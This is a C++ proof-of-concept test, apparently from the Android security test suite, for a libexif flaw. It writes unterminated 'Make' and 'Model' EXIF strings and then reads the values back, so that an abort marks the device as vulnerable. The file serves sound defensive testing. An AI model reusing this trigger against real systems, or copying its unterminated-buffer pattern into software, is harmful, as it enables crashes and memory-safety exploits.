/**
 * Copyright (C) 2020 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

#include <unistd.h>
#include <utils/Log.h>
#include <signal.h>
#include <string>

extern "C" {
#include <libexif/exif-data.h>
}

#include "../includes/common.h"

namespace std {

template <>
struct default_delete<ExifEntry> {
    inline void operator()(ExifEntry* entry) const { exif_entry_unref(entry); }
};

template <>
struct default_delete<ExifData> {
    inline void operator()(ExifData* data) const { exif_data_unref(data); }
};

template <>
struct default_delete<ExifMem> {
    inline void operator()(ExifMem* mem) const { exif_mem_unref(mem); }
};

}  // namespace std

std::unique_ptr<ExifEntry> addVariableLengthEntry(ExifData* exif_data, ExifIfd ifd,
        ExifTag tag, ExifFormat format, uint64_t components, unsigned int size) {
    // Remove old entry if exists.
    exif_content_remove_entry(exif_data->ifd[ifd],
            exif_content_get_entry(exif_data->ifd[ifd], tag));
    std::unique_ptr<ExifMem> mem(exif_mem_new_default());
    if (mem.get() == nullptr) {
        ALOGE("%s: Allocate memory for exif entry failed", __FUNCTION__);
        return nullptr;
    }

    std::unique_ptr<ExifEntry> entry(exif_entry_new_mem(mem.get()));
    if (entry.get() == nullptr) {
        ALOGE("%s: Allocate memory for exif entry failed", __FUNCTION__);
        return nullptr;
    }

    entry->data = static_cast<unsigned char *> (exif_mem_alloc(mem.get(), size));
    if (entry->data == nullptr) {
        ALOGE("%s: Allocate memory for exif entry failed", __FUNCTION__);
        return nullptr;
    }

    entry->tag = tag;
    entry->format = format;
    entry->components = components;
    entry->size = size;

    exif_content_add_entry(exif_data->ifd[ifd], entry.get());

    return entry;
}

bool setString(ExifData *exif_data, ExifIfd ifd, ExifTag tag, ExifFormat format,
        const std::string& buffer) {
    size_t entry_size = buffer.length();

    if (format == EXIF_FORMAT_ASCII) {
        entry_size++;
    }

    std::unique_ptr<ExifEntry> entry =
            addVariableLengthEntry(exif_data, ifd, tag, format, entry_size, entry_size);
    if (!entry) {
        ALOGE("%s: Adding entry failed", __FUNCTION__);
        return false;
    }

    memcpy(entry->data, buffer.c_str(), entry_size);

    return true;
}

std::unique_ptr<ExifEntry> addEntry(ExifData* exif_data, ExifIfd ifd, ExifTag tag) {
    std::unique_ptr<ExifEntry> entry(exif_content_get_entry(exif_data->ifd[ifd], tag));
    if (entry) {
        // exif_content_get_entry() won't ref the entry, so we ref here.
        exif_entry_ref(entry.get());
        return entry;
    }
    entry.reset(exif_entry_new());
    if (!entry) {
        ALOGE("%s: Allocate memory for exif entry failed", __FUNCTION__);
        return nullptr;
    }
    entry->tag = tag;
    exif_content_add_entry(exif_data->ifd[ifd], entry.get());
    exif_entry_initialize(entry.get(), tag);

    return entry;
}

bool setSRational(ExifData* exif_data, ExifIfd ifd, ExifTag tag, int32_t numerator,
        int32_t denominator) {
    std::unique_ptr<ExifEntry> entry = addEntry(exif_data, ifd, tag);
    if (!entry) {
        ALOGE("%s: Adding entry failed", __FUNCTION__);
        return false;
    }

    exif_set_srational(entry->data, EXIF_BYTE_ORDER_INTEL, {numerator, denominator});

    return true;
}

void content_foreach_func(ExifEntry *entry, void * /*callback_data*/) {
    char buf[1024];
    exif_entry_get_value(entry, buf, sizeof(buf));
}

void data_foreach_func(ExifContent *content, void *callback_data) {
    exif_content_foreach_entry(content, content_foreach_func, callback_data);
}

static void handler(int) {
    exit(EXIT_VULNERABLE);
}

int main() {
    signal(SIGABRT, handler);
    std::unique_ptr<ExifData> exif_data(exif_data_new());
    if (exif_data.get() == nullptr) {
        return EXIT_FAILURE;
    }

    // set the image options.
    exif_data_set_option(exif_data.get(), EXIF_DATA_OPTION_FOLLOW_SPECIFICATION);
    exif_data_set_data_type(exif_data.get(), EXIF_DATA_TYPE_COMPRESSED);
    exif_data_set_byte_order(exif_data.get(), EXIF_BYTE_ORDER_INTEL);

    // set exif version to 2.2.
    if (!setString(exif_data.get(), EXIF_IFD_EXIF, EXIF_TAG_EXIF_VERSION, EXIF_FORMAT_UNDEFINED,
            "0220")) {
        return EXIT_FAILURE;
    }

    // set exif make without string terminator at the end
    if (!setString(exif_data.get(), EXIF_IFD_0, EXIF_TAG_MAKE, EXIF_FORMAT_UNDEFINED, "M")) {
        return EXIT_FAILURE;
    }

    // set exif focal length
    if (!setSRational(exif_data.get(), EXIF_IFD_EXIF, EXIF_TAG_FOCAL_LENGTH, /*num*/ 1,
            /*den*/ 1)) {
        return EXIT_FAILURE;
    }

    exif_data_foreach_content(exif_data.get(), data_foreach_func, nullptr /*callback_data*/);

    // set exif make with string terminator
    if (!setString(exif_data.get(), EXIF_IFD_0, EXIF_TAG_MAKE, EXIF_FORMAT_ASCII, "Minolta")) {
        return EXIT_FAILURE;
    }

    // set exif model without string terminator
    if (!setString(exif_data.get(), EXIF_IFD_0, EXIF_TAG_MODEL, EXIF_FORMAT_UNDEFINED, "D")) {
        return EXIT_FAILURE;
    }

    exif_data_foreach_content(exif_data.get(), data_foreach_func, nullptr /*callback_data*/);

    return EXIT_SUCCESS;
}
